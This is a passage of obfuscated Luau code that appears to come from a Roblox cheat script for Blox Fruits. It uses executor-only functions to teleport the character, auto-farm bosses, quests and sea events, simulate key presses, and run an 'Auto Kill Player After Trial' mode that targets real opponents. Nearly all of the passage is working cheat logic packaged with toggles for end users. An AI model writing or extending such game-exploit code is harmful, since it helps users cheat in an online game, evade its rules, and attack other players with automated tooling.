											if math.abs(humanoidRootPart.Position.Y + 60) <= 175 then
												_tp(humanoidRootPart.CFrame * CFrame.new(0, 200, 50))
											else
												_tp(CFrame.new(
													humanoidRootPart.Position.X,
													140,
													humanoidRootPart.Position.Z
												))
											end

											if plr:DistanceFromCharacter(humanoidRootPart.Position) < 400 then
												UseGlobalSkills(nil, function()
													local autoTrialRace = _G.AutoTrialRace

													if not autoTrialRace then
														return autoTrialRace
													end

													local v93 = v314(value)

													if not v93 then
														local parent = v92.Parent

														if not parent then
															return parent
														end

														return v92.Health.Value > 0
													end

													return not v93
												end)
											end
										until
											not _G.AutoTrialRace
											or v314(value)
											or not v92.Parent
											or v92.Health.Value <= 0
									end
								elseif value == "Cyborg" then
									repeat
										task.wait()

										if not _G.AutoTrialRace or v314(value) then
											break
										end

										_tp(CFrame.new(28282.5703125, 14896.8505859375, 105.1042709350586))
									until not _G.AutoTrialRace or v314(value)
								elseif value == "Skypiea" then
									repeat
										task.wait()

										if not _G.AutoTrialRace or v314(value) then
											break
										end

										if child and plr:DistanceFromCharacter(child.Position) <= 1000 then
											_tp(workspace.Map.SkyTrial.Model.FinishPart.CFrame + Vector3.new(0, 2, 0))
											task.wait(3)
										end
									until not _G.AutoTrialRace or v314(value)
								elseif value == "Ghoul" or value == "Human" then
									repeat
										task.wait()

										if not _G.AutoTrialRace or v314(value) then
											break
										end

										for _, folder in ipairs(workspace.Enemies:GetChildren()) do
											local humanoidRootPart = folder:FindFirstChild("HumanoidRootPart")

											if
												humanoidRootPart
												and v6.Alive(folder)
												and (humanoidRootPart.Position - child.Position).Magnitude <= 1000
											then
												repeat
													task.wait()

													if
														not _G.AutoTrialRace
														or v314(value)
														or not (folder.Parent and v6.Alive(folder))
													then
														break
													end

													if plr:DistanceFromCharacter(humanoidRootPart.Position) <= 50 then
														for _, part in ipairs(folder:GetDescendants()) do
															if part:IsA("BasePart") then
																part.CanCollide = false
															end
														end
													end

													weaponSc(_G.ChooseWP or "Melee")
													_tp(humanoidRootPart.CFrame * CFrame.new(_G.ChooseWP == "Blox Fruit" and -7 or 7, 20, 0))

													if value == "Ghoul" then
														local v92 = folder
														pcall(function()
															v92.Humanoid:ChangeState(15)
															sethiddenproperty(plr, "SimulationRadius", 2000)
														end)
													end

													local autoTrialRace = _G.AutoTrialRace
													local v92

													if autoTrialRace then
														v92 = v314(value)
													else
														v92 = not autoTrialRace
													end
												until v92 or not folder.Parent or not v6.Alive(folder)

												break
											end
										end
									until not _G.AutoTrialRace or v314(value)
								end

								if not _G.AutoTrialRace then
									return
								end

								_G.TrialPhase = "door"
							end
						end)
					end
				end)
				local v317 = {}
				v317.Z = 0
				v317.X = 0
				v317.C = 0
				local v318 = {}
				v318.Z = 1.5
				v318.X = 2
				v318.C = 2.5
				local v319 = 500
				local v320 = 5

				local function v321(p)
					vim1:SendKeyEvent(true, p, false, game)
					task.wait(0.01)
					vim1:SendKeyEvent(false, p, false, game)
				end

				local function v322(trialKillTarget, instance, p): boolean
					if not trialKillTarget then
						return false
					end

					if not (trialKillTarget.Parent and instance) then
						return false
					end

					if not instance.Parent then
						return false
					end

					local humanoidRootPart = trialKillTarget:FindFirstChild("HumanoidRootPart")
					local humanoid = trialKillTarget:FindFirstChild("Humanoid")

					if not (humanoidRootPart and humanoid) then
						return false
					end

					if
						not (humanoid.Health <= 0)
						and not (v319 < (instance.Position - humanoidRootPart.Position).Magnitude)
					then
						local tool = plr.Character and plr.Character:FindFirstChildOfClass("Tool")
						local v96 = tool and tool.ToolTip == "Gun" and 100 or v320
						local position = (humanoidRootPart.CFrame * CFrame.new(0, 0, p and 200 or v96)).Position
						local cframe = CFrame.lookAt(position, humanoidRootPart.Position)
						local getgenv_2 = getgenv()
						getgenv_2.Mousepos = CFrame.new(humanoidRootPart.Position)
						local getgenv = getgenv()
						getgenv.TrialKillTarget = trialKillTarget
						_tp(cframe)
						return true
					end

					return false
				end

				task.spawn(function()
					while task.wait() do
						if not _G.Defeating then
							continue
						end

						local character = plr.Character
						local v96 = v15()

						if not (v96 and v6.Alive(character)) then
							continue
						end

						local v97, v98, v99 = pairs(workspace.Characters:GetChildren())
						local v100 = v319
						local v101

						for _, v102 in v97, v98, v99 do
							if not (v102.Name ~= plr.Name and v102:GetAttribute("CharTrialId") and v102:FindFirstChild("Humanoid") and v102:FindFirstChild("HumanoidRootPart")) then
								continue
							end

							if not (v102.Humanoid.Health > 0) then
								continue
							end

							local magnitude = (v96.Position - v102.HumanoidRootPart.Position).Magnitude

							if not (magnitude < v100) then
								continue
							end

							v101 = v102
							v100 = magnitude
						end

						if not v101 then
							continue
						end

						local v102 = _G.AutoDodgeSkillAfterTrial ~= false and v101:GetAttributes() or {}
						local v103 = 0

						while true do
							task.wait()
							local v104 = _G.Defeating
								and plr.Character == character
								and v6.Alive(character)
								and v101.Parent
								and v6.Alive(v101)
								and v101:GetAttribute("CharTrialId")
								and v15()

							if not v104 then
								break
							end

							if _G.SelectWeapon and not character:FindFirstChild(_G.SelectWeapon) then
								EquipWeapon(_G.SelectWeapon)
							end

							local v105

							if _G.AutoDodgeSkillAfterTrial == false then
								v105 = v102
								v103 = 0
							elseif v103 <= tick() then
								v105 = v101:GetAttributes()
								local v106, v107, v108 = pairs(v105)
								local v109

								if type(v106) == "function" then
									v109 = v106
									v106 = v107
								else
									local metatable = getmetatable(v106)
									local v110 = type(metatable) == "table" and rawget(metatable, "__iter")

									if v110 then
										v109, v106, v108 = v110(v106)
									else
										v109 = next
										v108 = nil
									end
								end

								while true do
									local v110
									v108, v110 = v109(v106, v108)

									if v108 == nil then
										break
									end

									if
										(v108:find("GunCooldown", 1, true) or v108:find("MeleeCooldown", 1, true) or v108:find("SwordCooldown", 1, true) or v108:find("BloxFruitCooldown", 1, true))
										and type(v110) == "number"
										and v110 > 0
										and v102[v108] ~= v110
									then
										v103 = tick() + 0.5
										break
									end
								end
							else
								v105 = v102
							end

							if not v322(v101, v104, tick() < v103) then
								break
							end

							if character:FindFirstChildOfClass("Tool") then
								local now = tick()

								if getgenv().SkillTrialZ and now - v317.Z >= v318.Z then
									v317.Z = now
									task.spawn(function()
										v321(Enum.KeyCode.Z)
									end)
								end

								if getgenv().SkillTrialX and now - v317.X >= v318.X then
									v317.X = now
									task.spawn(function()
										v321(Enum.KeyCode.X)
									end)
								end

								if getgenv().SkillTrialC and now - v317.C >= v318.C then
									v317.C = now
									task.spawn(function()
										v321(Enum.KeyCode.C)
									end)
								end
							end

							local defeating = _G.Defeating
							local v107 = if defeating then not v101.Parent else not defeating

							if
								v107
								or not v101:FindFirstChild("Humanoid")
								or v101.Humanoid.Health <= 0
								or not v101:GetAttribute("CharTrialId")
							then
								break
							end

							v102 = v105
						end

						local getgenv = getgenv()
						getgenv.TrialKillTarget = nil
					end
				end)
				v3:AddToggle({
					FarmFlags = { "Defeating" },
					Name = "Auto Kill Player After Trial",
					Description = "Bật chế độ tiêu diệt người chơi sau khi hoàn thành Race Trials",
					Default = false,
					Flag = "AutoKillPlayerAfterTrial",
					Callback = function(defeating)
						_G.Defeating = defeating

						if not defeating then
							local getgenv = getgenv()
							getgenv.TrialKillTarget = nil
						end
					end,
				})
				v3:AddToggle({
					Name = "Auto Dodge Skill",
					Description = "Tự động né khi đối thủ dùng chiêu trong trận đấu sau trial",
					Default = true,
					Flag = "AutoDodgeSkillAfterTrial",
					Callback = function(autoDodgeSkillAfterTrial)
						_G.AutoDodgeSkillAfterTrial = autoDodgeSkillAfterTrial
					end,
				})
				v3:AddToggle({
					Name = "Use Skill When Kill Player",
					Description = "Bật Chiêu Khi Farm Người Chơi",
					Default = false,
					Callback = function(p)
						local getgenv_2 = getgenv()
						getgenv_2.SkillTrialZ = p
						local getgenv_3 = getgenv()
						getgenv_3.SkillTrialX = p
						local getgenv = getgenv()
						getgenv.SkillTrialC = p
						v317 = { Z = 0, X = 0, C = 0 }
					end,
				})
				v56 = (callback2 + 3698718850) % 4294967296
				v69 = bit32.bxor(Players, 1385252132)
			end
		end

		Players = v32:MakeTab({ Title = "Sea Event", Icon = "puzzle" })

		if World3 then
			v3 = v32:MakeTab({ Title = "Draco/Prehistoric", Icon = "bone" })
			v3:AddSection("Dojo Trainer")
			local v323
			local v324 = tick()
			local v325 = 420
			local v326 = 0

			local function v327()
				_G.Dojo_WhiteBelt_Farm = false
				_G.PGB = false
				_G.SeaBeast1 = false
				_G.TerrorShark = false
				_G.Shark = false
				_G.Piranha = false
				_G.MobCrew = false
				_G.FishBoat = false
				_G.SailBoats = false
				_G.FarmEliteHunt = false
			end

			local function v328(p)
				local dojoo = _G.Dojoo

				if not dojoo then
					return dojoo
				end

				return p == v326
			end

			v3:AddToggle({
				FarmFlags = { "Dojoo" },
				Name = "Auto Dojo Trainer",
				Description = "Bật chế độ làm nhiệm vụ Dojo Belt",
				Default = false,
				Flag = "AutoDojoTrainer",
				Callback = function(dojoo, p)
					local dojoo2 = _G.Dojoo == true
					_G.Dojoo = dojoo
					v326 += 1

					if not dojoo then
						if not dojoo2 and p then
							return
						end

						v323 = nil
						v327()
					end
				end,
			})
			local v329 = {}
			v329.White = true
			v329.Yellow = true
			v329.Green = true
			v329.Purple = true
			v329.Red = true
			task.spawn(function()
				while task.wait(0.5) do
					if not _G.Dojoo then
						continue
					end

					local v73 = v326
					pcall(function()
						local character = plr.Character
						local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

						if not humanoidRootPart then
							return
						end

						if character.Humanoid.Health <= 0 then
							return
						end

						if not v328(v73) then
							return
						end

						local cframe = CFrame.new(5865.0234375, 1208.3154296875, 871.15185546875)
						local magnitude = (humanoidRootPart.Position - cframe.Position).Magnitude

						if v323 then
							local v74 = tick() - v324

							if
								(v323 == "Yellow" and 600 or v323 == "Red" and 600 or v325) <= v74
								and (v323 ~= "Red" or not (CheckTerrorShark() or CheckSeaBeast()))
							then
								v323 = nil
								v327()
							end
						end

						if v323 then
							if not v328(v73) then
								return
							end

							v327()

							if v323 == "White" then
								_G.Dojo_WhiteBelt_Farm = true
							elseif v323 == "Yellow" then
								_G.PGB = true
								_G.SeaBeast1 = true
								_G.TerrorShark = true
								_G.Shark = true
								_G.Piranha = true
								_G.MobCrew = true
								_G.FishBoat = true
								_G.SailBoats = true
							elseif v323 == "Green" then
								_G.SailBoats = true
							elseif v323 == "Purple" then
								_G.FarmEliteHunt = true
							else
								if v323 ~= "Red" then
									return
								end

								_G.SailBoats = true
								_G.TerrorShark = true
								_G.SeaBeast1 = true
							end
						else
							v327()

							if magnitude > 50 then
								_tp(cframe)
								return
							end

							local v74 = replicated.Modules.Net:FindFirstChild("RF/InteractDragonQuest"):InvokeServer(unpack({
								[1] = { NPC = "Dojo Trainer", Command = "RequestQuest" },
							}))

							if not v328(v73) then
								return
							end

							if type(v74) == "table" and v74.Quest and v74.Quest.BeltName then
								local beltName = v74.Quest.BeltName

								if v329[beltName] then
									if (v74.Quest.Progress or 0) >= (v74.Quest.Goal or 1) then
										v32:Notify({
											Title = "Auto Dojo",
											Content = "Đã hoàn thành đai " .. beltName .. "! Đang lấy đai mới...",
											Image = "rbxassetid://96220014754961",
											Duration = 5,
										})
										replicated.Modules.Net:FindFirstChild("RF/InteractDragonQuest"):InvokeServer(unpack({
											[1] = { NPC = "Dojo Trainer", Command = "ClaimQuest" },
										}))

										if not v328(v73) then
											return
										end

										task.wait(1)
									else
										v323 = beltName
										v324 = tick()
										v32:Notify({
											Title = "Auto Dojo",
											Content = "Bắt đầu farm nhiệm vụ đai: " .. beltName,
											Image = "rbxassetid://96220014754961",
											Duration = 5,
										})
									end
								else
									v32:Notify({
										Title = "Thông Báo Quan Trọng",
										Content = "Đai " .. beltName .. " không hỗ trợ tự động. Anh em tự làm tay nhé!",
										Image = "rbxassetid://96220014754961",
										Duration = 10,
									})
									_G.Dojoo = false
									v326 += 1
									v323 = nil
									v327()
								end
							else
								replicated.Modules.Net:FindFirstChild("RF/InteractDragonQuest"):InvokeServer(unpack({
									[1] = { NPC = "Dojo Trainer", Command = "ClaimQuest" },
								}))

								if not v328(v73) then
									return
								end

								task.wait(1)
							end
						end
					end)
				end
			end)
			v3:AddToggle({
				FarmFlags = { "FarmBlazeEM" },
				Name = "Auto Dragon Hunter",
				Description = "Bật chế độ farm Blaze Ember và tự động thu thập Blaze Ember",
				Default = false,
				Flag = "auto_dragon_hunter",
				Callback = function(farmBlazeEM)
					_G.FarmBlazeEM = farmBlazeEM
				end,
			})
			local v330 = 35046971
			(function()
				local v74 = 15773873
				local v75
				local flag = false

				local function fn()
					local v76 = v15()

					if not v76 then
						return false, nil, nil
					end

					if (v76.Position - Vector3.new(5866.08984375, 1209.530029296875, 809.5999755859375)).Magnitude > 10 then
						return false, nil, nil
					end

					flag = false
					local v77 = {}
					v77[1] = { Context = "Check" }
					local v78 = {}
					v78[1] = { Context = "RequestQuest" }
					pcall(function()
						replicated.Modules.Net["RF/DragonHunter"]:InvokeServer(unpack(v78))
					end)
					local success, result = pcall(function()
						return replicated.Modules.Net["RF/DragonHunter"]:InvokeServer(unpack(v77))
					end)

					if not success then
						return false, nil, nil
					end

					if not result then
						return false, nil, nil
					end

					if not result.Text then
						return false, nil, nil
					end

					local text = result.Text

					if string.find(text, "Defeat") then
						tonumber(string.sub(text, 8, 9))

						for _, v79 in pairs({ "Hydra Enforcer", "Venomous Assailant" }) do
							if string.find(text, v79) then
								return true, v79, 1
							end
						end

						return true, nil, 1
					end

					if not string.find(text, "Destroy") then
						return true, nil, nil
					end

					return true, nil, 2
				end

				getgenv().RealKidRawNotice.Event:Connect(function(value)
					if not _G.FarmBlazeEM then
						return
					end

					if not value:find("Task completed!", 1, true) then
						return
					end

					flag = true
				end)
				local v76 = 38029384

				local function fn2(_, name, p)
					local v77 = v75
					local v78 = v76

					if bit32.bxor(v78, 243793739) == 22662741 then
						local v79 = v76
						v76 = bit32.bxor(v79, 2915981491)
					end

					if v77 and v75.Parent and v75.Name == name and v6.Alive(v75) then
						v6.Kill(v75, _G.FarmBlazeEM)
						local primaryPart = v75.PrimaryPart

						if primaryPart then
							PosMon = v75.PrimaryPart.Position
						else
							PosMon = primaryPart
						end

						BringEnemy()
					else
						v75 = nil
						local total = 0
						local children = workspace.Enemies:GetChildren()
						local v79 = #children
						local v80 = 1

						while true do
							total += v80

							if not (total <= v79) then
								break
							end

							local child = children[total]

							if child.Name == name and v6.Alive(child) then
								v75 = child
								break
							end
						end

						if not v75 then
							_tp(p)
						end
					end
				end

				local spawn = task.spawn
				local v77 = (bit32.bxor)(v74, 351536649)
				v76 = bit32.bxor(38029384, v77)
				spawn(function()
					while task.wait(Sec) do
						if _G.FarmBlazeEM then
							pcall(function()
								local Players2 = game:GetService("Players")
								local localPlayer = Players2.LocalPlayer
								local character = localPlayer.Character
								local humanoid = character and character:FindFirstChild("Humanoid")

								if not humanoid then
									return
								end

								if humanoid.Health <= 0 then
									return
								end

								local v78, v79, v80 = fn()

								if not v78 then
									_tp(CFrame.new(5866.09, 1209.53, 809.6))
								elseif v80 == 1 and (v79 == "Hydra Enforcer" or v79 == "Venomous Assailant") then
									while true do
										task.wait()

										if flag then
											break
										end

										fn2(
											true,
											v79,
											CFrame.new(4620.61572265625, 1002.2954711914062, 399.0868835449219)
										)

										if not _G.FarmBlazeEM then
											return
										end

										if flag then
											return
										end

										if not localPlayer.Character then
											return
										end

										if localPlayer.Character.Humanoid.Health <= 0 then
											return
										end
									end
								elseif v80 == 2 then
									while true do
										task.wait()

										if flag then
											break
										end

										local character2 = localPlayer.Character
										local humanoidRootPart = character2
											and character2:FindFirstChild("HumanoidRootPart")
										local humanoid2 = character2 and character2:FindFirstChild("Humanoid")

										if not (humanoidRootPart and humanoid2) then
											return
										end

										if humanoid2.Health <= 0 then
											return
										end

										local meshestree_Cube = workspace.Map.Waterfall.IslandModel:FindFirstChild(
											"Meshes/tree_Cube",
											true
										)

										if meshestree_Cube then
											if (meshestree_Cube.Position - humanoidRootPart.Position).Magnitude > 100 then
												_tp(meshestree_Cube.CFrame * CFrame.new(4, 0, 0))
											else
												local getgenv = getgenv()
												getgenv.Mousepos = CFrame.new(meshestree_Cube.Position)
												UseGlobalSkills(nil, function()
													local farmBlazeEM = _G.FarmBlazeEM

													if not farmBlazeEM then
														return farmBlazeEM
													end

													return not flag
												end)
											end
										end

										if not _G.FarmBlazeEM then
											return
										end

										if flag then
											return
										end

										if not localPlayer.Character then
											return
										end

										if localPlayer.Character.Humanoid.Health <= 0 then
											return
										end
									end
								end
							end)
						end
					end
				end)
				task.spawn(function()
					while wait(Sec) do
						if _G.FarmBlazeEM then
							pcall(function()
								if not workspace.EmberTemplate:FindFirstChild("Part") then
									return
								end

								game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = workspace.EmberTemplate.Part.CFrame
							end)
						end
					end
				end)
				v330 = (bit32.bxor)(v74, 48658059)
			end)()
			v2 = 378142311
			callback2 = (v56 + v330) % 4294967296

			if callback2 == callback2 then
				Players = callback2 - callback2 % 1
			end

			v3:AddSection("Drago Trial")
			v3:AddToggle({
				FarmFlags = { "DragoV1" },
				Name = "Auto Drago (V1)",
				Description = "Bật để tự động làm Nhiệm Vụ 1, tự động sự kiện Tiền Sử và thu thập Trứng Rồng",
				Default = false,
				Flag = "AutoDragoV1",
				Callback = function(dragoV)
					_G.DragoV1 = dragoV
				end,
			})
			local v331

			local function v332(): string
				local map = workspace:FindFirstChild("Map")
				local prehistoricIsland = map and map:FindFirstChild("PrehistoricIsland")
				local core = prehistoricIsland and prehistoricIsland:FindFirstChild("Core")
				local spawnedDragonEggs = core and core:FindFirstChild("SpawnedDragonEggs")

				if not (spawnedDragonEggs and spawnedDragonEggs:FindFirstChild("DragonEgg")) then
					if not workspace.Enemies:FindFirstChild("Lava Golem") then
						local volcanoRocks = core and core:FindFirstChild("VolcanoRocks")

						if not volcanoRocks then
							return "Find"
						end

						for _, child in pairs(volcanoRocks:GetChildren()) do
							local vfxLayer = child:FindFirstChild("VFXLayer")
							local at0 = vfxLayer and vfxLayer:FindFirstChild("At0")
							local glow = at0 and at0:FindFirstChild("Glow")

							if glow and glow.Enabled then
								return "Event"
							end
						end

						return "Find"
					end

					return "Event"
				end

				return "Egg"
			end

			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if _G.DragoV1 and GetM("Dragon Egg") <= 0 then
							local v77 = v331

							if v77 then
								v331 = v77
							else
								v331 = {
									Find = _G.Prehis_Find,
									Skills = _G.Prehis_Skills,
									Eggs = _G.Prehis_DE,
								}
							end

							local v78 = v332()
							_G.Prehis_Find = v78 == "Find"
							_G.Prehis_Skills = v78 == "Event"
							_G.Prehis_DE = v78 == "Egg"
						else
							if not v331 then
								return
							end

							_G.Prehis_Find = v331.Find
							_G.Prehis_Skills = v331.Skills
							_G.Prehis_DE = v331.Eggs
							v331 = nil
						end
					end)
				end
			end)
			local v333 = false
			local v334 = false
			local v335 = false
			local v336 = false

			local function v337()
				local total = 0

				for _, v81 in ipairs(GetInventory(true)) do
					if v81.Name == "Fire Flower" then
						total += v81.Count or 1
					end
				end

				return total
			end

			local v338 = (bit32.bxor)(v2, 100513567)

			callback2 = function(autoFireFlowers)
				_G.AutoFireFlowers = autoFireFlowers

				if v338 + 440342875 == 349128424 then
					local v82 = v338
					v338 = bit32.bxor(v82, 1872836823)

					if not autoFireFlowers then
						v333 = false
						v335 = false
					end
				elseif not autoFireFlowers then
					v333 = false
					v335 = false
				end
			end

			callback3 = (bit32.bxor)(v2, 443442574)
			Players = v338
			v338 = bit32.bxor(Players, callback3)
			v3:AddToggle({
				FarmFlags = { "AutoFireFlowers" },
				Name = "Auto Drago (V2)",
				Description = "Bật để tự động tiêu diệt Hải Tặc Rừng và thu thập Hoa Lửa",
				Default = false,
				Flag = "AutoDragoV2",
				Callback = callback2,
			})
			task.spawn(function()
				local function fn()
					local fireFlowers = workspace:FindFirstChild("FireFlowers")

					if not fireFlowers then
						return
					end

					for _, model in pairs(fireFlowers:GetChildren()) do
						if model:IsA("Model") and model.PrimaryPart then
							return model, model.PrimaryPart, model:FindFirstChild("ProximityPrompt")
						end
					end
				end

				while task.wait(Sec) do
					if not _G.AutoFireFlowers or not v333 or v335 then
						continue
					end

					pcall(function()
						if v337() >= 5 then
							v335 = true
							return
						end

						local v84, v85, v86 = fn()

						if v84 then
							local v87 = v15()

							if not v87 then
								return
							end

							if (v85.Position - v87.Position).Magnitude >= 8 then
								_tp(v85.CFrame)
							else
								if not v86 then
									return
								end

								if not fireproximityprompt then
									return
								end

								fireproximityprompt(v86, 1)
								task.wait(0.5)
							end
						else
							local v87 = GetConnectionEnemies("Forest Pirate")

							if not v87 then
								_tp(CFrame.new(-13206.452148438, 425.89199829102, -7964.5537109375))
							elseif v6.Alive(v87) then
								while true do
									task.wait()
									v6.Kill(v87, _G.AutoFireFlowers)
									local v88 = fn()

									if not _G.AutoFireFlowers then
										break
									end

									if not v6.Alive(v87) or v88 then
										return
									end
								end
							else
								_tp(CFrame.new(-13206.452148438, 425.89199829102, -7964.5537109375))
							end
						end
					end)
				end
			end)
			v3:AddToggle({
				FarmFlags = { "DragoV3" },
				Name = "Auto Drago (V3)",
				Description = "Bật để tham gia sự kiện biển và tiêu diệt Terro Shark",
				Default = false,
				Flag = "AutoDragoV3",
				Callback = function(dragoV)
					_G.DragoV3 = dragoV

					if not dragoV then
						v334 = false
						v336 = false
					end
				end,
			})
			local v339
			task.spawn(function()
				while task.wait(Sec) do
					if _G.DragoV3 and v334 and not v336 then
						v339 = v339 or {
							Danger = _G.DangerSc,
							Sail = _G.SailBoats,
							Terror = _G.TerrorShark,
						}
						_G.DangerSc = "Lv Infinite"
						_G.SailBoats = true
						_G.TerrorShark = true
					elseif v339 then
						_G.DangerSc = v339.Danger or "Lv 1"
						_G.SailBoats = v339.Sail
						_G.TerrorShark = v339.Terror
						v339 = nil
					end
				end
			end)
			task.spawn(function()
				while task.wait(Sec) do
					if _G.AutoFireFlowers or _G.DragoV3 then
						pcall(function()
							if tostring(plr.Data.Race.Value) ~= "Draco" then
								return
							end

							if v333 and _G.AutoFireFlowers and not v335 then
								return
							end

							if v334 and _G.DragoV3 and not v336 then
								return
							end

							local v85 = v15()
							local cframe = CFrame.new(5814.42724609375, 1208.3267822265625, 884.5785522460938)

							if not v85 then
								return
							end

							if (v85.Position - cframe.Position).Magnitude > 20 then
								_tp(cframe)
							else
								local rfInteractDragonQuest = replicated.Modules.Net:FindFirstChild("RF/InteractDragonQuest")

								if not (v335 and _G.AutoFireFlowers or v336 and _G.DragoV3) then
									local v86 = rfInteractDragonQuest:InvokeServer({
										NPC = "Dragon Wizard",
										Command = "Speak",
									})
									local availableVQuest = v86 and v86.AvailableVQuest

									if availableVQuest == "V2InProgress" and _G.AutoFireFlowers then
										v333 = true
										return
									end

									if availableVQuest == "V3InProgress" and _G.DragoV3 then
										v334 = true
										return
									end

									if
										availableVQuest == "V2" and _G.AutoFireFlowers
										or availableVQuest == "V3" and _G.DragoV3
									then
										rfInteractDragonQuest:InvokeServer({
											NPC = "Dragon Wizard",
											Command = "Ascension",
											Action = "Begin",
										})

										if availableVQuest ~= "V2" then
											v334 = true
											return
										end

										local v87 = rfInteractDragonQuest:InvokeServer({
											NPC = "Dragon Wizard",
											Command = "Speak",
										})
										local v88 = v87 and v87.AvailableVQuest == "V2InProgress"

										if v88 then
											v333 = v88
										else
											v333 = false
										end

										return
									elseif availableVQuest ~= "V2TurnInReady" or not _G.AutoFireFlowers then
										if availableVQuest ~= "V3TurnInReady" then
											return
										end

										if not _G.DragoV3 then
											return
										end
									end
								end

								rfInteractDragonQuest:InvokeServer({
									NPC = "Dragon Wizard",
									Command = "Ascension",
									Action = "Complete",
								})
								v333 = false
								v334 = false
								v335 = false
								v336 = false
							end
						end)
					end
				end
			end)
		else
			Players:AddSection("Sea Event / Setting Sail")
			Players:AddButton({
				Name = "Remove Sky Fog",
				Description = "Xóa sương mù, hiệu ứng trời để tăng FPS",
				Callback = function()
					if Lighting:FindFirstChild("LightingLayers") then
						Lighting.LightingLayers:Destroy()
					end

					if Lighting:FindFirstChild("SeaTerrorCC") then
						Lighting.SeaTerrorCC:Destroy()
					end

					if not Lighting:FindFirstChild("FantasySky") then
						return
					end

					Lighting.FantasySky:Destroy()
				end,
			})
			local options2 = {
				"Guardian",
				"PirateGrandBrigade",
				"MarineGrandBrigade",
				"PirateBrigade",
				"MarineBrigade",
				"PirateSloop",
				"MarineSloop",
				"Beast Hunter",
			}
			v3 = World2 and { "Lv 1" }
				or World3 and { "Lv 1", "Lv 2", "Lv 3", "Lv 4", "Lv 5", "Lv 6", "Lv Infinite" }
				or nil
			Players:AddDropdown({
				Name = "Choose Boats",
				Options = options2,
				Multi = false,
				Default = "MarineGrandBrigade",
				Flag = "ChooseBoats",
				Callback = function(selectedBoat)
					_G.SelectedBoat = selectedBoat
				end,
			})
			Players:AddDropdown({
				Name = "Target Boat Owner",
				Options = { "My Boat", "Nearest Boat" },
				Multi = false,
				Default = "My Boat",
				Flag = "SelectBoatTarget",
				Callback = function(targetBoatOwner)
					_G.TargetBoatOwner = targetBoatOwner
				end,
			})
			Players:AddButton({
				Name = "Buy Boats",
				Description = "Mua thuyền đã chọn",
				Callback = function()
					replicated.Remotes.CommF_:InvokeServer("BuyBoat", _G.SelectedBoat)
				end,
			})
			Players:AddDropdown({
				Name = "Choose Sea Level",
				Description = "Chọn Sea Level",
				Options = v3,
				Multi = false,
				Default = "Lv 1",
				Flag = "ChooseSeaLevel",
				Callback = function(dangerSc)
					_G.DangerSc = dangerSc
				end,
			})
			Players:AddDropdown({
				Name = "Boat Speed",
				Default = "220",
				Options = { "140", "180", "200", "220", "300", "350" },
				Flag = "BoatSpeedV7",
				Callback = function(p)
					local getgenv = getgenv()
					getgenv.BoatSpeed = math.clamp(tonumber(p) or 140, 140, 350)

					if v18 then
						v18:Cancel()
						v18 = nil
					end

					v148()
					v20 = Vector3.new(0, 0, 0)
				end,
			})
			Players:AddToggle({
				FarmFlags = { "SailBoats" },
				Name = "Auto Sail Boat",
				Description = "Tự đi ra biển bằng thuyền",
				Default = false,
				Flag = "AutoSailBoat",
				Callback = function(sailBoats)
					_G.SailBoats = sailBoats
				end,
			})
			callback2 = {
				Name = "Auto Reset When Boat Is Lost",
				Description = "Reset về Tiki mua thuyền khi mất thuyền",
				Default = false,
				Flag = "AutoResetLostBoat",
			}
			local v341 = 207868036

			v3 = function(autoResetLostBoat)
				_G.AutoResetLostBoat = autoResetLostBoat

				if v341 + 366921442 ~= 504652989 then
					return
				end

				local v73 = v341
				v341 = bit32.bxor(v73, 2957965695)
			end

			v2 = bit32.bxor(v69, 885582376)
			callback3 = v341
			v341 = bit32.bxor(callback3, v2)
			callback2.Callback = v3
			Players:AddToggle(callback2)
			task.spawn(function()
				while task.wait(Sec) do
					if not _G.SailBoats or _G.AutoSeaEventWithFriend then
						continue
					end

					pcall(function()
						local v75 = CheckBoat()
						local v76 = _G.Shark and CheckShark()
							or _G.TerrorShark and CheckTerrorShark()
							or _G.MobCrew and CheckFishCrew()
							or _G.Piranha and CheckPiranha()
							or _G.FishBoat and CheckEnemiesBoat()
							or _G.SeaBeast1 and CheckSeaBeast()
							or _G.PGB and CheckPirateGrandBrigade()
							or _G.HCM and CheckHauntedCrew()

						if v75 then
							if v76 then
								return
							end

							if _G.Leviathan1 and CheckFrozenDimension() then
								return
							end

							if plr.Character.Humanoid.Sit == false then
								local v77 = v75.VehicleSeat.CFrame * CFrame.new(0, 1, 0)
								_tp(v77, "seat")
							else
								repeat
									task.wait()
									local newCFrame, v77, v78, v79, v80

									if World3 then
										if _G.DangerSc == "Lv 1" then
											newCFrame = CFrame.new
											v77 = -21998.375
											v78 = 30.0006084
											v79 = -682.309143
											v80 = newCFrame(v77, v78, v79)
										elseif _G.DangerSc == "Lv 2" then
											newCFrame = CFrame.new
											v77 = -26779.5215
											v78 = 30.0005474
											v79 = -822.858032
											v80 = newCFrame(v77, v78, v79)
										elseif _G.DangerSc == "Lv 3" then
											newCFrame = CFrame.new
											v77 = -31171.957
											v78 = 30.0001011
											v79 = -2256.93774
											v80 = newCFrame(v77, v78, v79)
										elseif _G.DangerSc == "Lv 4" then
											newCFrame = CFrame.new
											v77 = -34054.6875
											v78 = 30.2187767
											v79 = -2560.12012
											v80 = newCFrame(v77, v78, v79)
										elseif _G.DangerSc == "Lv 5" then
											newCFrame = CFrame.new
											v77 = -38887.5547
											v78 = 30.0004578
											v79 = -2162.99023
											v80 = newCFrame(v77, v78, v79)
										elseif _G.DangerSc == "Lv 6" then
											newCFrame = CFrame.new
											v77 = -44541.7617
											v78 = 30.0003204
											v79 = -1244.8584
											v80 = newCFrame(v77, v78, v79)
										elseif _G.DangerSc == "Lv Infinite" then
											newCFrame = CFrame.new
											v77 = -10000000
											v78 = 31
											v79 = 37016.25
											v80 = newCFrame(v77, v78, v79)
										end
									elseif World2 and _G.DangerSc == "Lv 1" then
										newCFrame = CFrame.new
										v77 = -64.32857513427734
										v78 = 40.09910583496094
										v79 = 7370.44287109375
										v80 = newCFrame(v77, v78, v79)
									end

									local v81 = v80 or CFrame.new(-21998.375, 30.0006084, -682.309143)
									local fishBoat = _G.FishBoat
									local v82 = if fishBoat then not fishBoat else CheckEnemiesBoat()

									if not v82 then
										local pgb = _G.PGB

										if pgb then
											v82 = not pgb
										else
											v82 = CheckPirateGrandBrigade()
										end
									end

									if not v82 then
										local terrorShark = _G.TerrorShark

										if terrorShark then
											v82 = not terrorShark
										else
											v82 = CheckTerrorShark()
										end
									end

									_tp(v81 * CFrame.new(0, GetStableBoatHeight(0, 300, v82), 0), "boat")
								until
									not _G.SailBoats
									or CheckShark() and _G.Shark
